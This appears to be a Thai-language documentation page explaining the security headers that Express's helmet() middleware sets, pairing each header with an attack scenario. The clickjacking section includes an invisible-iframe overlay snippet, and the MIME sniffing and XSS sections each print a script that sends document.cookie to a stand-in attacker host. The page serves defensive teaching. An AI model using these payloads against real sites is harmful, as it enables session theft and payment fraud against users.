---
title: '🛡️ Security Headers — Attack Scenarios'
description: 'helmet() ป้องกันอะไรบ้าง? แต่ละ Header ป้องกันการโจมตีแบบไหน? พร้อมตัวอย่างสถานการณ์จริง'
---

# 🛡️ Security Headers — Attack Scenarios

ในโค้ดจริงของโปรเจกต์นี้ (`src/server.js`) มีบรรทัดเดียว:

```js
app.use(helmet());
```

helmet() = middleware ที่ใส่ **HTTP Security Headers** อัตโนมัติ 7+ ตัว  
ป้องกัน attack ที่อาศัยช่องโหว่ใน **Browser** (ไม่ใช่ server โดยตรง)

**ก่อนใช้ helmet:**
```text
HTTP/1.1 200 OK
X-Powered-By: Express    ← บอก hacker ว่าใช้ Express (รู้จุดอ่อน)
```

**หลังใช้ helmet:**
```text
HTTP/1.1 200 OK
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'
Strict-Transport-Security: max-age=63072000; includeSubDomains
X-DNS-Prefetch-Control: off
X-XSS-Protection: 0
Referrer-Policy: no-referrer
```

**7 เกราะที่ helmet ใส่ให้:**  
1. `X-Frame-Options: DENY` — ป้องกัน **Clickjacking**
2. `X-Content-Type-Options: nosniff` — ป้องกัน **MIME Sniffing**
3. `Content-Security-Policy` — ป้องกัน **XSS**
4. `Strict-Transport-Security` — ป้องกัน **HTTPS Downgrade**
5. `X-DNS-Prefetch-Control: off` — ป้องกัน **DNS Privacy Leak**
6. `X-XSS-Protection: 0` — ป้องกัน **XSS Filter Side Channel**
7. `Referrer-Policy: no-referrer` — ป้องกัน **Information Leak**

---

## 1. Clickjacking — `X-Frame-Options: DENY`

### ทำงานยังไง
`X-Frame-Options: DENY` สั่ง browser ว่า **ห้ามเว็บอื่นเอาเว็บเราไปใส่ใน `<iframe>`** เด็ดขาด

Browser จะปฏิเสธการโหลดหน้าเว็บนี้ใน `<iframe>` ทันที

### ทำไมถึงสำคัญ
ปกติเว็บอื่นสามารถทำ `<iframe src="https://เรา.com/payment">` แล้วซ้อนทับด้วยปุ่มปลอม — user คลิกปุ่มปลอมแต่จริงๆ คลิกปุ่มจ่ายเงินของเรา

### สถานการณ์จริง — ถูกโจมตี

```html
<!-- เว็บแฮกเกอร์ -->
<iframe src="https://เรา.com/payment" style="opacity:0; position:absolute; top:0; left:0;">
</iframe>
<button style="position:absolute; top:10px; left:10px;">
  กดรับของรางวัลฟรี!
</button>
```

- user เข้าเว็บแฮกเกอร์
- เห็นปุ่ม "กดรับของรางวัลฟรี!"
- คลิก → จริงๆ คลิกปุ่ม "ยืนยันชำระเงิน" ของเว็บเราใน iframe
- **user จ่ายเงินให้แฮกเกอร์โดยไม่รู้ตัว**

### ป้องกันได้
`X-Frame-Options: DENY` → browser เห็น header นี้ → โหลด iframe ไม่ได้ → user มองไม่เห็นปุ่มของเรา → กดไม่ได้

---

## 2. MIME Sniffing — `X-Content-Type-Options: nosniff`

### ทำงานยังไง
บอก Browser ว่า: **"เชื่อ Content-Type ที่ server บอกเท่านั้น อย่าเดาเอง"**

### ทำไมถึงสำคัญ
Browser ปกติจะดู content ภายในไฟล์แล้วเดา type เอง (MIME sniffing) — ถ้า server บอกว่าเป็น `image/jpeg` แต่เนื้อหาข้างในเป็น JavaScript, browser อาจรันเป็น JS ได้!

แฮกเกอร์อัปโหลดไฟล์รูปที่ซ่อน `<script>` ไว้ข้างใน  
server ส่งกลับเป็น `Content-Type: image/jpeg`  
browser ที่ไม่มี `nosniff` อาจรัน script นั้น

### สถานการณ์จริง — ถูกโจมตี

```
1. แฮกเกอร์อัปโหลด "profile.jpg" ที่จริงข้างในเป็น:
   <script>fetch("https://hacker.com/steal?cookie="+document.cookie)</script>

2. Server เก็บไว้ใน database ส่งเป็น:
   Content-Type: image/jpeg

3. user เปิดหน้าโปรไฟล์ → Browser เห็นว่าเป็น .jpg
   → แต่ browser ไม่มี nosniff → browser sniff เนื้อหา
   → เห็น <script> → รันเป็น JS → cookie user โดนขโมย
```

### ป้องกันได้
`X-Content-Type-Options: nosniff` → browser เห็น `image/jpeg` ใน header → **render เป็นรูปเท่านั้น** ไม่รัน script แน่นอน

---

## 3. XSS (Cross-Site Scripting) — `Content-Security-Policy`

### ทำงานยังไง
กำหนดว่า: **"script จากที่ไหนรันได้บ้าง / resource ไหน (script, style, image, font) โหลดได้จาก origin ไหน"**

ถ้าไม่ได้อยู่ใน whitelist → **block ทันที**

### ทำไมถึงสำคัญ
XSS คือแฮกเกอร์หาช่องแทรก `<script>` เข้าหน้าเว็บเรา (ผ่าน input ที่ไม่ได้ sanitize)  
CSP เป็น **"ด่านสุดท้าย"** — ถึงแม้ script แทรกเข้ามาได้ Browser ก็ไม่รัน

### สถานการณ์จริง — ถูกโจมตี

```
1. ผู้ใช้กรอก comment:
   <script>
     fetch("https://hacker.com/steal?cookie=" + document.cookie)
   </script>

2. Backend ไม่ sanitize input → save ลง database

3. user คนอื่นเปิดหน้า comment → browser โหลด script → cookie โดนขโมย
```

### ป้องกันได้
`Content-Security-Policy: default-src 'self'`  
→ Browser รู้ว่า **script จาก 'self' (domain เราเอง) เท่านั้นที่รันได้**  
→ `<script>` ที่แทรกมาไม่มี origin รู้จัก → block → **ไม่รัน** ✅

---

## 4. HTTPS Downgrade — `Strict-Transport-Security`

### ทำงานยังไง
บอก browser: **"เว็บนี้ต้องใช้ HTTPS เสมอ ห้ามใช้ HTTP"**  
Browser จะจำคำสั่งนี้ตาม `max-age` ที่กำหนด

### ทำไมถึงสำคัญ
ผู้ใช้พิมพ์ `mybank.com` ใน browser → browser ส่ง `HTTP` request ก่อน  
แฮกเกอร์บน Wi-Fi เดียวกัน (public Wi-Fi) อาจดัก request แรก (HTTP) แล้ว **downgrade** ให้ไม่เข้ารหัส — อ่านข้อมูลที่ส่งไปมาได้หมด

### สถานการณ์จริง — ถูกโจมตี

```
1. ผู้ใช้ต่อ Wi-Fi สาธารณะที่ร้านกาแฟ
2. พิมพ์ https://เรา.com/payment
3. แต่ browser ส่ง HTTP request แรก (ก่อน redirect)
4. แฮกเกอร์ใน Wi-Fi เดียวกันดัก request → ตอบ HTTP กลับ → user ไม่ได้เชื่อมต่อ HTTPS
5. ข้อมูลบัตรเครดิต, password ถูกส่งเป็น plain text → แฮกเกอร์อ่านได้หมด
```

### ป้องกันได้
`Strict-Transport-Security: max-age=31536000; includeSubDomains`  
→ Browser จำว่า "เว็บนี้ต้อง HTTPS" (1 ปี)  
→ ครั้งต่อไป browser **redirect เป็น HTTPS ใน browser ก่อนส่ง request ออกไป**  
→ แฮกเกอร์ดัก HTTP request ไม่ทันเพราะ browser ส่ง HTTPS ตั้งแต่แรก ✅

---

## 5. DNS Privacy Leak — `X-DNS-Prefetch-Control: off`

### ทำงานยังไง
บอก browser: **"ห้าม pre-resolve DNS ล่วงหน้า"**

ค่า `off` = ปิดการคาดเดา DNS ที่ browser จะทำอัตโนมัติ

### ทำไมถึงสำคัญ
Browser ทั่วไปจะ **เดา** link ที่ user อาจคลิกแล้ว resolve DNS ล่วงหน้า (เพื่อให้โหลดเร็วขึ้น)  
แต่พฤติกรรมนี้ทำให้ **DNS request ถูกส่งไปยัง domain ที่ user ยังไม่ได้คลิก**  
— leakage ผ่าน DNS logs / timing attack แฮกเกอร์ใช้ดูว่าผู้ใช้อาจเกี่ยวข้องกับ domain ไหน

### สถานการณ์จริง — ถูกโจมตี

```
1. เว็บเราโหลด <a href="https://phishing-site.com">อ่านต่อ</a>
2. browser pre-fetch DNS → ส่ง DNS request ไป phishing-site.com
3. แฮกเกอร์ monitor DNS logs → รู้ว่าผู้ใช้เห็น link นี้
4. ใช้ข้อมูลต่อยอด phishing attack
```

### ป้องกันได้
`X-DNS-Prefetch-Control: off` → browser ไม่ pre-fetch DNS → ไม่มี DNS request โดยไม่จำเป็น ✅

---

## 6. XSS Filter Side Channel — `X-XSS-Protection: 0`

### ทำงานยังไง
ค่า `0` = **ปิด** built-in XSS filter ของ browser เก่า (IE / Chrome รุ่นเก่า)

ฟังดูแปลก แต่มีเหตุผล...

### ทำไมถึงสำคัญ
XSS filter รุ่นเก่า (XSS Auditor ของ Chrome / IE) มีช่องโหว่:  
**แฮกเกอร์ใช้พฤติกรรมของ filter เองมาเดาว่า page มีเนื้อหาอะไร** (side-channel attack)

### สถานการณ์จริง — ถูกโจมตี

```
1. แฮกเกอร์ส่ง link:  https://เรา.com/search?q=<script>...
2. ถ้า browser ตรวจจับ XSS ได้ → filter จะ block → หน้าต่างกัน (block page)
3. ถ้า browser ตรวจจับไม่ได้ → filter ไม่ทำงาน → หน้าโหลดปกติ
4. แฮกเกอร์วัดว่า block หรือไม่ → รู้ว่าคำค้นหาของตัวเองรอด filter หรือไม่
5. ใช้ข้อมูลนี้ปรับ payload เพื่อ bypass filter
```

### ป้องกันได้
`X-XSS-Protection: 0` → ปิด filter เก่า → ไม่มีพฤติกรรมให้วัด → ไม่มี side channel  
แล้วใช้ **CSP แทน** ซึ่งแข็งแกร่งกว่า ✅

---

## 7. Information Leak — `Referrer-Policy: no-referrer`

### ทำงานยังไง
เมื่อ user คลิก link ออกจากเว็บเรา — browser ปกติจะส่ง header `Referer` (สะกดผิดจาก "Referrer") บอก URL หน้าปัจจุบัน  
`no-referrer` สั่งว่า **ห้ามส่งเด็ดขาด**

### ทำไมถึงสำคัญ
ถ้า URL มีข้อมูลลับ เช่น:
- `/dashboard?token=abc123`
- `/reset-password?code=xyz789`
- `/admin/users/edit/5`

เวลาคลิก link ไปเว็บอื่น — **เว็บปลายทางจะได้รับ URL ทั้งหมด!**  
ข้อมูลลับรั่วไหล

### สถานการณ์จริง — ถูกโจมตี

```
1. ผู้ใช้จ่ายเงินเสร็จ → หน้า /payment/receipt?orderId=9999&amount=5000
2. user คลิก link "กลับสู่หน้าแรก" ที่เป็น link ไป google.com
3. Browser ส่ง Referer: https://เรา.com/payment/receipt?orderId=9999&amount=5000
4. Google Analytics / เว็บโฆษณาเห็น URL เต็ม → รู้ว่า user ซื้ออะไร จ่ายเท่าไหร่
```

### ป้องกันได้
`Referrer-Policy: no-referrer` → browser **ไม่ส่ง Referer header เลย**  
→ เว็บปลายทางไม่รู้ว่า user มาจากไหน → ไม่มีข้อมูลรั่ว ✅

---

## สรุป: helmet() ป้องกันอะไรบ้าง

| Header | ป้องกัน | สถานการณ์ | ทำไมถึงสำคัญ |
|--------|---------|-----------|-------------|
| `X-Frame-Options: DENY` | **Clickjacking** | เว็บแฮกเกอร์เอาเราใส่ iframe ลวงคลิก | user จ่ายเงินให้แฮกเกอร์โดยไม่รู้ตัว |
| `X-Content-Type-Options: nosniff` | **MIME Sniffing** | รูปภาพปลอมที่ซ่อน script | browser รัน script ในรูป → ขโมย cookie |
| `Content-Security-Policy` | **XSS** | แทรก script ผ่าน input | script โดน block แม้แทรกเข้ามาได้ |
| `Strict-Transport-Security` | **HTTPS Downgrade** | ดัก HTTP แรกบน Wi-Fi สาธารณะ | browser redirect เป็น HTTPS ก่อนส่ง request |
| `X-DNS-Prefetch-Control: off` | **DNS Privacy Leak** | browser pre-fetch DNS โดยไม่จำเป็น | ไม่มี DNS request รั่วไป domain อื่น |
| `X-XSS-Protection: 0` | **XSS Filter Side Channel** | filter เก่ามีพฤติกรรมให้วัด | ปิด side channel → ใช้ CSP แทน |
| `Referrer-Policy: no-referrer` | **Information Leak** | URL ที่มี token/orderId รั่วไปเว็บอื่น | ไม่ส่ง Referer header เลย |

> **ที่มา:** โค้ดจริง `src/server.js` — `app.use(helmet())` — helmet Version 8.x (Express 5)
